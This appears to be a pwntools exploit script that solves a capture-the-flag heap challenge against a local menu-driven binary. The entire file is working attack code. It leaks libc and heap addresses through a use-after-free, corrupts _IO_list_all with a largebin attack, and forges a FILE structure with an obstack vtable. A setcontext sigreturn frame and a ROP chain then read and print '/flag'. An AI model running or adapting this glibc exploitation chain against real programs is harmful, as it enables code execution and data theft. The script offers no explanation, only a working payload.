from pwn import *
context(arch='amd64', os='linux', log_level='debug')
p=process("./main")
e=ELF("./main")
#libc=ELF('/lib/x86_64-linux-gnu/libc.so.6')
libc=ELF('./libc.so.6')
def menu(choose):
    p.sendlineafter("Which option do you choose? \n",str(choose))
def add(index,size):
    menu(1)
    p.sendlineafter("Enter index: \n",str(index))
    p.sendlineafter("Enter size: \n",str(size))
    

def free(index):
    menu(3)
    p.sendafter("Enter index: \n",str(index))
    
def show(index):
    menu(4)
    p.sendafter("Enter index: \n",str(index))
def edit(index,data):
    menu(2)
    p.sendafter("Enter index: \n",str(index))
    p.sendafter("Enter data: \n",data)

add(0,0x410)
add(2,0x320)
add(3,0x420)#d10
add(4,0x410)
add(1,0x20)
free(0)
show(0)
leak_libc=u64(p.recv(6)+b"\x00\x00")
print(f"leak_libc:{hex(leak_libc)}")
libc.address=leak_libc-0x203b20
free(3)
show(3)
leak_heap=u64(p.recv(6)+b"\x00\x00")#0 heap  5c0
print(f"leak_heap:{hex(leak_heap)}")
add(5,0x430)
add(0,0x410)
free(0)
show(3)
lib=u64(p.recv(6)+b"\x00\x00")
file_addr = leak_heap+0x750
payload_addr = file_addr + 0x10
frame_addr = file_addr + 0x168
rop_addr = frame_addr + 0xf8
buf_addr = rop_addr + 0x100
 
obstack_addr = file_addr + 0x110
ch_1_addr = obstack_addr + 8 + 1
fake_file = b""
fake_file += p64(1)  # _IO_read_end
fake_file += p64(0)  # _IO_read_base
fake_file += p64(0)  # _IO_write_base
fake_file += p64(ch_1_addr)  # _IO_write_ptr
fake_file += p64(ch_1_addr)  # _IO_write_end
fake_file += p64(0)  # _IO_buf_base;
fake_file += p64(0)  # _IO_buf_end should usually be (_IO_buf_base + 1)
fake_file += p64(0) * 4  # from _IO_save_base to _markers
fake_file += p64(0)  # the FILE chain ptr
fake_file += p32(2)  # _fileno for stderr is 2
fake_file += p32(0)  # _flags2, usually 0
fake_file += p64(frame_addr)  # _old_offset, -1
fake_file += p16(1)  # _cur_column
fake_file += b"\x00"  # _vtable_offset
fake_file += b"\n"  # _shortbuf[1]
fake_file += p32(0)  # padding
fake_file += p64(libc.sym['_IO_2_1_stdout_'] + 0x1ea0)  # _IO_stdfile_1_lock
fake_file += p64(0xFFFFFFFFFFFFFFFF)  # _offset, -1
fake_file += p64(0)  # _codecvt, usually 0
fake_file += p64(file_addr + 0x10)  # _IO_wide_data_1
fake_file += p64(0) * 3  # from _freeres_list to __pad5
fake_file += p32(0xFFFFFFFF)  # _mode, usually -1
fake_file += b"\x00" * 19  # _unused2
fake_file = fake_file.ljust(0xD8 - 0x10, b'\x00')  # adjust to vtable
fake_file += p64(libc.address + 0x02026C0)  # fake vtable
fake_file += p64(file_addr + 0xe8)  # next
fake_file += p64(0)  # write_base
fake_file += p64(0)  # write_ptr
fake_file += p64(ch_1_addr)  # write_end
fake_file += p64(0)  # written
fake_file += p64(11)  # mode
fake_file += p64(obstack_addr)  # obstack
fake_file += p64(0) * 6
fake_file += p64(next(libc.search(asm('mov rdx, [rdi+0x8]; mov rax, [rdi]; mov rdi, rdx; jmp rax;'), executable=True)))  # chunkfun
fake_file += p64(0)  # freefun
fake_file += p64(frame_addr)  # extra_arg
fake_file += p8(1)  # use_extra_arg

frame = SigreturnFrame()
frame.rdi = buf_addr
frame.rsi = 0
frame.rsp = rop_addr
frame.rip = libc.sym['open']
#print(type(frame))

frame = bytearray(bytes(frame))
frame[0x0:0x0 + 8] = p64(libc.sym['setcontext'] + 61)
frame[8:8 + 8] = p64(frame_addr)
print(hexdump(frame))

#frame = str(frame)

rop = b''
rop += p64(next(libc.search(asm('pop rdi; ret;'), executable=True)))
rop += p64(3)
rop += p64(next(libc.search(asm('pop rsi; ret;'), executable=True)))
rop += p64(buf_addr)
rop += p64(next(libc.search(asm('pop rax ; ret'), executable=True)))
rop += p64(rop_addr+0x58)
rop += p64(next(libc.search(asm('mov rdx, qword ptr [rax] ; mov qword ptr [rax], rdi ; mov rax, rdx ; ret'), executable=True)))
rop += p64(libc.sym['read'])
rop += p64(next(libc.search(asm('pop rdi; ret;'), executable=True)))
rop += p64(buf_addr)
rop += p64(libc.sym['puts'])
rop += p64(0x100)
payload = b''
payload += fake_file
assert len(payload) <= frame_addr - payload_addr
payload = payload.ljust(frame_addr - payload_addr, b'\x00')
print(hexdump(payload))
payload += frame
print(hexdump(payload))

assert len(payload) <= rop_addr - payload_addr
payload = payload.ljust(rop_addr - payload_addr, b'\x00')
payload += rop
assert len(payload) <= buf_addr - payload_addr
payload = payload.ljust(buf_addr - payload_addr, b'\x00')
payload += b'/flag\x00'
edit(3,p64(lib)*2+p64(leak_heap+0x750)+p64(libc.sym["_IO_list_all"]-0x20))
add(6,0x330)
edit(3,payload)

add(21,0x200)






p.interactive()
